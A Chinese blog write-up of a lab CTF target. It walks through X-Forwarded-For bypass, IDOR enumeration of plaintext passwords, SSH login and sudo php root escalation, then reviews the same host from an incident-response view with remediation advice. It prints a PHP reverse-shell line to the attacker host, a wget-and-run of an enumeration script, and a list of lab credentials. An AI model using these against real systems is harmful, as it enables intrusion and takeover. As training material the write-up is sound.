---
slug: me-and-my-girlfriend-1-incident-review
format: essay
lang: zh-CN
author: Zoran
maturity: growing
draft: false
publication: approved
title: "越权遍历与账户root分析"
description: 从 X-Forwarded-For 绕过本地限制、越权遍历用户资料，到 alice 账号被 SSH 爆破登录并用 sudo php 提权。同一个靶场先按攻击路径走一遍，再按应急响应的顺序查一遍。
date: 2024-08-18
tags:
  - CISP-PTE
  - Web 安全
  - 靶场
  - 越权
  - 应急响应
updated: 2026-12-30
---

同一个 Web 应用，先被当成靶场打了一遍，再被当成事故现场查了一遍。

靶机地址是 `192.168.100.161`，攻击机是 `192.168.100.134`，都在本地实验网段里。前半段从外网视角拿到两个 flag，后半段换成甲方的视角，只凭主机上的日志和文件记录还原攻击过程。

前半段的入口是一个只允许本地访问的首页，后半段的入口是一个被爆破登录的 `alice` 账号。两条线索最后指向同一个漏洞：用户资料页用 `user` 参数直接取数据，没有和当前会话绑定。

## 0x01 目标发现与端口扫描

靶机 IP 未知，先在网段内找存活主机。`netdiscover` 是 Kali 自带的 ARP 扫描工具，适合在同一个二层网络里找机器。

```bash
netdiscover
```

![netdiscover 的扫描结果。列表里出现了 192.168.100.161，也就是后面所有操作的靶机。](https://e5d9f02.webp.fi/studio/v1/faaead1f-5a61-44b5-a76c-760a52dae35e.jpg)

拿到 IP 后做端口扫描。`-p-` 扫全部端口，`-A` 加上系统、版本和默认脚本探测。

```bash
nmap -p- -A 192.168.100.161
```

![nmap 的扫描结果。靶机开放了 22 和 80 两个端口，SSH 版本和 Apache 版本都在输出里。](https://e5d9f02.webp.fi/studio/v1/3dc233b1-842d-4486-9770-52196ee9293c.jpg)

只开了 SSH 和 80。SSH 端口先放着，弱口令在后面有了用户名和密码才用得上。突破口在 80。

## 0x02 目录扫描与 robots.txt

先扫目录，看有没有现成的后台或备份文件。

```bash
python3 dirsearch.py -u http://192.168.100.161/ -e .txt,php,html,json
```

![dirsearch 的扫描结果。这一轮没有扫出可以直接利用的目录或文件。](https://e5d9f02.webp.fi/studio/v1/2cdfeade-5ea3-4f7d-a0b4-185f100442b8.jpg)

扫描结果里没有可用信息，只能回到 80 端口本身。首页之外还有几个线索来自两个文本文件。

访问 `/robots.txt`：

![robots.txt 的原始页面。内容只有两行，声明了 User-Agent 和一条 Allow 规则。](https://e5d9f02.webp.fi/studio/v1/4873dd42-0589-48a0-93a9-22c24593c550.jpg)

```http
User-Agent: *
Allow: /heyhoo.txt
```

`robots.txt` 指到了 `/heyhoo.txt`。这个文件不是目录，只是一句提示。

![heyhoo.txt 的原始页面。文件内容是一句英文提示，让访问者继续侦察、攻击并拿到 shell。](https://e5d9f02.webp.fi/studio/v1/c93c2f26-6851-44e6-a47d-41c50bd60264.jpg)

> Great! What you need now is reconn, attack and got the shell

接着看 `/misc/` 目录。目录列表是开着的，里面有一个 `process.php`。

![/misc 目录的原始列表。目录里只有一个 process.php，修改时间是 2019-12-13。](https://e5d9f02.webp.fi/studio/v1/236920da-5994-47ff-b6fd-341fd4b02393.jpg)

| Name             | Last modified    | Size | Description |
| ---------------- | ---------------- | ---- | ----------- |
| Parent Directory | -                |      |             |
| process.php      | 2019-12-13 11:21 | 1.5K |             |

`/config/` 目录同样是开着的，里面有一个 `config.php`。

![/config 目录的原始列表。目录里只有一个 config.php，大小 88 字节。](https://e5d9f02.webp.fi/studio/v1/4d7afe26-70c3-4ac2-bd8e-0b8149427de2.jpg)

| Name       | Last modified    | Size | Description |
| ---------- | ---------------- | ---- | ----------- |
| config.php | 2019-12-13 13:24 | 88   |             |

这两个 PHP 文件现在还拿不到源码，先记下位置。

## 0x03 只允许本地访问的首页

直接访问首页，页面提示只允许本地登录。

![首页的原始页面。页面显示 Who are you? Hacker! 和 Sorry This Site Can Only Be Accessed local!，后半句被红框圈出。](https://e5d9f02.webp.fi/studio/v1/5892804b-f8fc-4930-bf93-f47e17197319.jpg)

应用把「本地」判断成了请求头里的来源地址。客户端可以自己写 `X-Forwarded-For`，所以这一步不需要任何服务端漏洞。

> `X-Forwarded-For` 本来是代理服务器用来记录原始客户端地址的字段，应用只有在确认请求确实来自可信代理时才能采信它。[MDN 对 X-Forwarded-For 的说明](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Headers/X-Forwarded-For)

在 Burp 里加一条 Match/Replace 规则，让每个请求都带上这个头。

![Burp 的选项面板。截图圈出了 Proxy 选项下的「匹配和替换」入口，列表里是已有的 User-Agent 替换规则。](https://e5d9f02.webp.fi/studio/v1/5d16be94-3052-49a5-83d4-77651cc53875.jpg)

```http
X-Forwarded-For: localhost
```

![Burp 的 Edit match/replace rule 对话框。类型是请求标头，匹配一栏留空，替换一栏填的是 X-Forwarded-For: localhost。](https://e5d9f02.webp.fi/studio/v1/4e457f2a-df78-4899-a70b-8c99b2e840fd.jpg)

加上请求头之后，首页正常显示，注册和登录入口都出来了。

![修改请求头之后的首页。页面显示 Welcome To Ceban Corp，导航里多了 Home、Login、Register 和 About。](https://e5d9f02.webp.fi/studio/v1/716583f7-7040-4dfd-af68-ed14060101e1.jpg)

同一套请求也可以直接带参数访问 `index.php`。

![带 X-Forwarded-For 请求头访问 page=index 的页面。页面正常显示，说明服务端只检查了这个请求头。](https://e5d9f02.webp.fi/studio/v1/3c639b9e-3480-449a-a228-f1f0b29a4d19.jpg)

首页的结构里有登录和注册，还有几个带参数的页面。SQL 注入和本地文件包含都试过，没有结果，这条路走不通。

## 0x04 注册、登录与越权遍历

页面不能直接登录，那就先注册一个账号。

![注册页面。表单只有 Name、Email、Username 和 Password 四个字段。](https://e5d9f02.webp.fi/studio/v1/e0824017-5f3a-4f56-aa4e-34a0c4d8f46b.jpg)

![填好信息的注册表单。Username 一栏填的是 admin，密码一栏是掩码。](https://e5d9f02.webp.fi/studio/v1/ebddfb67-ab3a-4b05-8c7a-1eaa0d39a84f.jpg)

登录之后，地址栏里出现了一个熟悉的参数。

![登录后的首页。地址是 index.php?page=dashboard&user_id=12，页面显示 Welcome Back!。](https://e5d9f02.webp.fi/studio/v1/cecb5e11-5ad8-4d6c-816c-d65bfa6daa10.jpg)

带参数的页面先试注入，没有结果。换成改 `user_id` 的值：13 没有数据，11 也没有，改成 1 之后页面又出现了别人的资料。

![把 user_id 改成 1 之后的资料页。页面显示了 eweuhtandingan 的用户名和密码，开发者工具里密码框的值是 skuyatuh。](https://e5d9f02.webp.fi/studio/v1/0cb3795c-714a-4480-8b8c-c92c26796ec5.jpg)

页面直接把用户名和密码都渲染出来了，密码框的值在 HTML 里是明文。服务端没有校验当前会话对应的用户是谁，这是横向越权：只要知道别人的编号，就能读到别人的资料。

把这个请求交给 Burp Intruder，对 `user_id` 做遍历。

![Sniffer 面板里的请求。攻击类型是 Sniper，user_id=1 的值被标记成 payload 位置，请求头里带着 X-Forwarded-For: localhost。](https://e5d9f02.webp.fi/studio/v1/a1d6939e-c467-4f74-abff-e52debe04229.jpg)

![Intruder attack 3 的结果。请求编号从 0 到 12，状态码都是 200，长度在 1434 到 1455 之间，编号 8 的行被选中。](https://e5d9f02.webp.fi/studio/v1/7d12f64d-0490-48c5-bab8-8016b29cb78a.jpg)

| 用户名           | 密码        |
| ---------------- | ----------- |
| eweuhtandingan   | skuyatuh    |
| aingmaung        | qwerty!!!   |
| sundatea         | indONEsia   |
| sedihaingmah     | cedihhihihi |
| alice            | 4lic3       |
| abdikasepak      | dorrrrr     |

一共拿到 6 组账号密码，其中有的用户没有密码。数据库里的密码是明文存储的。

## 0x05 SSH 登录与第一个 flag

有了账号密码，回过头来打 22 端口。

```text
alice 4lic3
```

![SSH 弱口令检查工具的结果。目标 192.168.100.161，端口 22，账号 alice，密码 4lic3，用时 633 毫秒。](https://e5d9f02.webp.fi/studio/v1/879920c0-4a65-47f3-96a1-1f99267343e8.jpg)

用这对凭据登录 SSH，第一个 flag 就在 `alice` 的家目录里。

![alice 家目录里的终端。ls -alt 列出 .my_secret 目录，进入后 cat flag1.txt 输出了第一个 flag 和一段提示文字。](https://e5d9f02.webp.fi/studio/v1/50d011b7-0e77-4e46-a639-e66a9b0ffaf0.jpg)

## 0x06 提权与第二个 flag

当前权限是普通用户，下一步是提权。先在攻击机上起一个 HTTP 服务，把枚举脚本传上去。

```bash
python2 -m SimpleHTTPServer
```

![攻击机上的 SimpleHTTPServer。服务监听 0.0.0.0 的 8000 端口。](https://e5d9f02.webp.fi/studio/v1/f874640d-e87f-4f48-9c2c-d12bc7899691.jpg)

```bash
wget http://192.168.100.134:8000/LinEnum.sh
chmod 777 LinEnum.sh
./LinEnum.sh
```

![靶机下载 LinEnum.sh 的终端。wget 从 192.168.100.134:8000 取到脚本，文件大小 46631 字节，保存成功。](https://e5d9f02.webp.fi/studio/v1/49baddb9-4b88-4101-a7fd-705169c11cf3.jpg)

`LinEnum.sh` 的输出里有一条 sudo 权限：`alice` 可以用 root 身份运行 `/usr/bin/php`，条目上标着 `NOPASSWD`。实际执行时终端仍然提示输入密码，用 `alice` 自己的密码就能通过。

![LinEnum 的输出片段。截图里写着 alice 可以在不提供密码的情况下用 root 权限运行 /usr/bin/php。](https://e5d9f02.webp.fi/studio/v1/a1a5c4df-a1b5-4340-9296-ee58f8f40ab7.jpg)

脚本的 `-s` 和 `-t` 参数分别做更深的 sudo 检查和耗时测试。

```bash
./LinEnum.sh -s -t
```

![LinEnum 帮助信息的对照翻译。左边是英文选项说明，右边是对应的中文解释。](https://e5d9f02.webp.fi/studio/v1/6726bd0f-98c1-4ea4-9c8d-568f08a893f7.jpg)

既然能以 root 身份跑 PHP，就让 PHP 执行一条反弹 shell 的命令。

```php
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.100.134/10086 0>&1'");
?>
```

![靶机上执行 sudo php 2.php 的终端。命令先提示输入 alice 的密码，随后返回到攻击机。](https://e5d9f02.webp.fi/studio/v1/500a5313-09cb-4018-8e88-9928737f8ac9.jpg)

![攻击机收到 root shell 的终端。连接来自 192.168.100.161，id 显示 uid=0(root)，在 /root 下 cat flag2.txt 输出了第二个 flag。](https://e5d9f02.webp.fi/studio/v1/15506ae9-6036-40ce-92ab-97c7bf1527a6.jpg)

第二个 flag 是 `/root/flag2.txt`。提权的根因不是内核漏洞，而是给普通用户开放了 `sudo php`：PHP 能执行任意系统命令，等于直接给了 root。

## 0x07 应急响应：登录痕迹

攻击部分到这里结束。换个身份，按应急响应的顺序重新看这台主机。

文件被盗说明有人登录过。先用 `lastlog` 看每个用户最近一次登录。

![lastlog 的输出。alice 这一行有登录时间和来源 192.168.100.165，root 是本地 tty1 登录，其余用户都显示 Never logged in。](https://e5d9f02.webp.fi/studio/v1/d518f84b-818a-4ca6-9d91-cbaaa72eeb82.jpg)

`lastlog` 只能说明 `alice` 最近登录过。失败的登录要看 `lastb`。

![lastb 的输出。失败记录全部来自 192.168.100.165，用户名有 alice、abdikase、sedihain、eweuhtan、sundatea 和 aingmaun。](https://e5d9f02.webp.fi/studio/v1/4f7fc44e-2ed4-40fa-9362-dfd84415389b.jpg)

失败记录全部来自 `192.168.100.165`，时间集中在 8 月 14 日 14:42，是 SSH 爆破留下的痕迹。再用 `last` 看成功登录的来源。

![last 的输出。alice 有一条来自 192.168.100.165 的远程登录，登录时间是 8 月 14 日 14:43，其余是本地 tty1 和来自 192.168.18.9 的登录。](https://e5d9f02.webp.fi/studio/v1/10c7db9f-b44f-4a50-a60b-8b6022c4ec14.jpg)

`alice` 的登录来源不一致：12 月 13 日是本地 `tty1` 和 `192.168.18.9`，8 月 14 日 14:43 则是 `192.168.100.165`。爆破在 14:42，成功登录在 14:43，账号可以确认被外部利用。

## 0x08 应急响应：账号与进程

药方有一部分只有高权限用户能看到，所以要确认有没有其他 UID 为 0 的账号。

```bash
awk -F: '{if ($3==0)print $1}' /etc/passwd
cat /etc/passwd | grep -E "/bin/bash$"
```

![排查高权限账号的终端。UID 为 0 的用户只有 root，能用 /bin/bash 登录的有 root、alice、eweuhtandingan、aingmaung 和 sundatea。](https://e5d9f02.webp.fi/studio/v1/28161f46-7898-40b0-b731-19ec65a7e371.jpg)

没有多余的 root 账号。攻击者是借 `alice` 的身份提权，再以 root 身份操作。

接着看网络连接和进程。

```bash
netstat -anlp | more
```

![netstat 的输出。监听的 TCP 端口只有本机的 MySQL 3306、SSH 22 和 Apache 80，其余是 dhclient 的 UDP 端口。](https://e5d9f02.webp.fi/studio/v1/76a3cb66-cee1-4bf0-920c-0854e69e8975.jpg)

```bash
top
```

![top 的输出。负载是 0.00，CPU 99.4% 空闲，进程列表里都是系统进程。](https://e5d9f02.webp.fi/studio/v1/5bff38af-9228-48e0-9905-22541f0433c3.jpg)

没有发现其他恶意进程，CPU 也没有异常占用，可以排除挖矿。

## 0x09 应急响应：文件与历史命令

下一步找攻击者留下的文件。先查 24 小时内被修改过的 PHP 文件。

```bash
find ./ -mtime 0 -name "*.php"
```

![find -mtime 0 的输出。命令没有返回任何文件，Web 目录里没有 PHP 文件被改动。](https://e5d9f02.webp.fi/studio/v1/6a36304d-ef17-4dfe-9e9f-30f0e4831223.jpg)

Web 目录里没有改动，再把范围放到整个文件系统，查 48 小时内新增的文件。

```bash
find / -ctime -2 | more | grep php
```

![find -ctime -2 的输出。结果里有 /home/alice/.my_secret/shell.php 和 /var/lib/php5 下的会话文件，/proc 下的报错可以忽略。](https://e5d9f02.webp.fi/studio/v1/ff34b537-a8bc-47fa-ba22-279a7b5e3de4.jpg)

`alice` 的家目录下有 `shell.php`。`alice` 的命令历史能还原出完整的过程。

![alice 的 .bash_history。记录里有 cat flag2.txt、passwd、wget 下载 LinEnum.sh、chmod 777、vim shell.php 和 sudo php shell.php。](https://e5d9f02.webp.fi/studio/v1/0c1898cf-d53a-45a1-9308-9a45b0c73e65.jpg)

历史记录和前面的结论对得上：下载提权检查脚本，写入 `shell.php`，再用 `sudo php` 执行。

找到后门文件后直接删除。

![删除后门的终端。在 /home/alice/.my_secret 下执行 rm -rf shell.php，命令没有报错。](https://e5d9f02.webp.fi/studio/v1/6130149b-5462-409a-bde4-00360f8ccafd.jpg)

## 0x0a 应急响应：入口与整改

最后一步是回答「`alice` 为什么会被利用」。主机开放了 Web 服务，答案在 Apache 日志里。

![Apache 访问日志。请求全部来自 192.168.100.165，时间从 14:39:47 到 14:45:53，user_id 在 1 到 4 之间反复出现。](https://e5d9f02.webp.fi/studio/v1/b54c3be4-30f3-44e7-b5ff-f4f47b7a6b06.jpg)

日志里的请求来自 `192.168.100.165`，也就是 `lastb` 里爆破 SSH 的那个地址。它从 14:39 开始遍历 `user_id`，在 Web 页面上拿到了明文密码，14:42 开始爆破 SSH，14:43 登录成功。

![资料页的完整截图。地址是 index.php?page=profile&user_id=1，页面直接显示了 eweuhtandingan 的用户名和密码。](https://e5d9f02.webp.fi/studio/v1/0328518f-a3a0-43bd-819c-8c147192ce33.jpg)

整个链条里有四个可以直接整改的点。

| 发现的问题 | 整改建议 |
| --- | --- |
| 资料页用 `user` 参数取数据，不校验会话 | 按当前会话的用户 ID 查询，越权检查在服务端完成 |
| 密码明文存储 | 使用 `password_hash()` 一类的慢哈希存储 |
| 信任客户端传来的 `X-Forwarded-For` | 只在可信代理后面读取该请求头，或者改用真实来源地址 |
| `alice` 可以免密码 `sudo php` | 收回这条 sudo 授权，Web 账号不保留提权路径 |

处置过程中的每一步都带上时间戳，整理成报告交付。

从 `X-Forwarded-For` 到 `/root/flag.txt`，攻击路径上的每一步都在主机上留下了对应的记录：登录日志里有来源 IP，文件时间戳里有 `shell.php`，命令历史里有 `sudo php`。应急响应做的事情，就是把这些记录按时间重新排一遍。
